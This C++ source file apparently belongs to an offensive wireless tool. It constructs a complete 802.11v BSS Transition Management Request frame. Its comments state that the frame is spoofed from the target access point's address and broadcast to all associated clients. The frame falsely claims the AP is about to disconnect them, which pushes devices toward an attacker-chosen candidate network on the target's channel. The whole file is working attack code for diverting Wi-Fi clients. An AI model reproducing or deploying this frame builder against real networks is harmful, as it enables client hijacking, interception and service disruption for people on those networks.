/**
 * @file btm.cpp
 * @brief Pure WNM BTM Request frame construction (ADR-0134). No radio, no Serial — native lane.
 */
#include "net/btm.h"

#include <cstring>

namespace sapper {

namespace {
// Named byte offsets into the fixed 46-byte BTM Request frame (ADR-0134), so the layout reads as the
// 802.11 management + WNM structure it is rather than a run of magic indices.
constexpr size_t kOffFc0 = 0;        // frame-control byte 0: version + type + subtype.
constexpr size_t kOffFc1 = 1;        // frame-control byte 1: flags (all zero for this frame).
constexpr size_t kOffAddr1 = 4;      // DA = broadcast (6 bytes) — every associated client at once.
constexpr size_t kOffAddr2 = 10;     // SA = BSSID (6 bytes) — the frame is spoofed from the AP.
constexpr size_t kOffAddr3 = 16;     // A3 = BSSID (6 bytes).
constexpr size_t kOffSeqCtrl = 22;   // sequence control (2 bytes) — left zero, the radio fills it.
constexpr size_t kOffCategory = 24;  // WNM body start: Category.
constexpr size_t kOffAction = 25;    // Action (BSS Transition Management Request).
constexpr size_t kOffDialogToken = 26;
constexpr size_t kOffRequestMode = 27;
constexpr size_t kOffDisassocTimer = 28;    // 2 bytes, little-endian.
constexpr size_t kOffValidityInterval = 30;
constexpr size_t kOffIeTag = 31;            // Neighbor Report element tag.
constexpr size_t kOffIeLen = 32;            // Neighbor Report element length.
constexpr size_t kOffIeCandidate = 33;      // Neighbor Report body: candidate BSSID (6 bytes).
constexpr size_t kOffIeBssidInfo = 39;      // BSSID Info (4 bytes, little-endian).
constexpr size_t kOffIeOperatingClass = 43;
constexpr size_t kOffIeChannel = 44;
constexpr size_t kOffIePhyType = 45;
constexpr size_t kMacLen = 6;

// Frame-control byte 0 for a management Action frame: protocol version 0, type management (0) in bits
// 2-3, subtype Action (13 == 0b1101) in bits 4-7 => (13 << 4) = 0xD0.
constexpr uint8_t kFcMgmtAction = 0xD0;
// WNM category (10) and the BSS Transition Management Request action (7) — the hashcat/802.11 numbering
// that identifies this as a steering request, not a query or a response.
constexpr uint8_t kWnmCategory = 0x0A;
constexpr uint8_t kBtmRequestAction = 0x07;
// Request Mode bits (802.11v): bit 0 = Preferred Candidate List Included, bit 2 = Disassociation
// Imminent. We set both so the frame carries a candidate and claims the AP is about to drop the client.
constexpr uint8_t kReqModePreferredCandidateList = 0x01;
constexpr uint8_t kReqModeDisassocImminent = 0x04;
constexpr uint8_t kBtmRequestMode =
    static_cast<uint8_t>(kReqModePreferredCandidateList | kReqModeDisassocImminent);
// Disassociation Timer in TUs: the number of 1.024 ms units the AP claims remain before it disassociates
// the client. A short, plausible horizon so a honouring client acts promptly. Architecture-derived.
constexpr uint16_t kBtmDisassocTimerTu = 200;
// Validity Interval: beacon intervals the candidate list stays valid. Generous so the candidate is not
// treated as already stale.
constexpr uint8_t kBtmValidityInterval = 0xFF;
// Neighbor Report element: tag 52, with a 13-byte body (BSSID 6 + BSSID Info 4 + Operating Class 1 +
// Channel 1 + PHY Type 1) and no subelements.
constexpr uint8_t kNeighborReportTag = 52;
constexpr uint8_t kNeighborReportBodyLen = 13;
// Operating Class 81: the 2.4 GHz band, channels 1-13 (the band the hunt sweeps). The candidate is named
// on the target's own channel, so this class is correct for every hunt target.
constexpr uint8_t kOperatingClass2g = 81;
// PHY Type 7 (HT): a plausible modern PHY for the candidate; purely descriptive in the Neighbor Report.
constexpr uint8_t kPhyTypeHt = 7;
}  // namespace

size_t buildBtmRequestFrame(uint8_t* out, size_t cap, const uint8_t bssid[6], const uint8_t candidate[6],
                            uint8_t channel, uint8_t dialogToken) {
    if (out == nullptr || bssid == nullptr || candidate == nullptr) return 0;  // fail loud (§3).
    if (cap < kBtmFrameLen) return 0;  // refuse, never truncate (quality-bar §3).

    std::memset(out, 0, kBtmFrameLen);  // duration, seq, BSSID Info, and the Addr1 broadcast tail are zero.
    out[kOffFc0] = kFcMgmtAction;
    out[kOffFc1] = 0x00;
    std::memset(&out[kOffAddr1], 0xFF, kMacLen);  // DA = broadcast FF:FF:FF:FF:FF:FF.
    std::memcpy(&out[kOffAddr2], bssid, kMacLen);
    std::memcpy(&out[kOffAddr3], bssid, kMacLen);

    out[kOffCategory] = kWnmCategory;
    out[kOffAction] = kBtmRequestAction;
    out[kOffDialogToken] = dialogToken;
    out[kOffRequestMode] = kBtmRequestMode;
    out[kOffDisassocTimer] = static_cast<uint8_t>(kBtmDisassocTimerTu & 0xFF);
    out[kOffDisassocTimer + 1] = static_cast<uint8_t>((kBtmDisassocTimerTu >> 8) & 0xFF);
    out[kOffValidityInterval] = kBtmValidityInterval;

    out[kOffIeTag] = kNeighborReportTag;
    out[kOffIeLen] = kNeighborReportBodyLen;
    std::memcpy(&out[kOffIeCandidate], candidate, kMacLen);
    // BSSID Info (kOffIeBssidInfo, 4 bytes) stays zero from the memset: we assert no capabilities.
    out[kOffIeOperatingClass] = kOperatingClass2g;
    out[kOffIeChannel] = channel;
    out[kOffIePhyType] = kPhyTypeHt;

    return kBtmFrameLen;
}

}  // namespace sapper
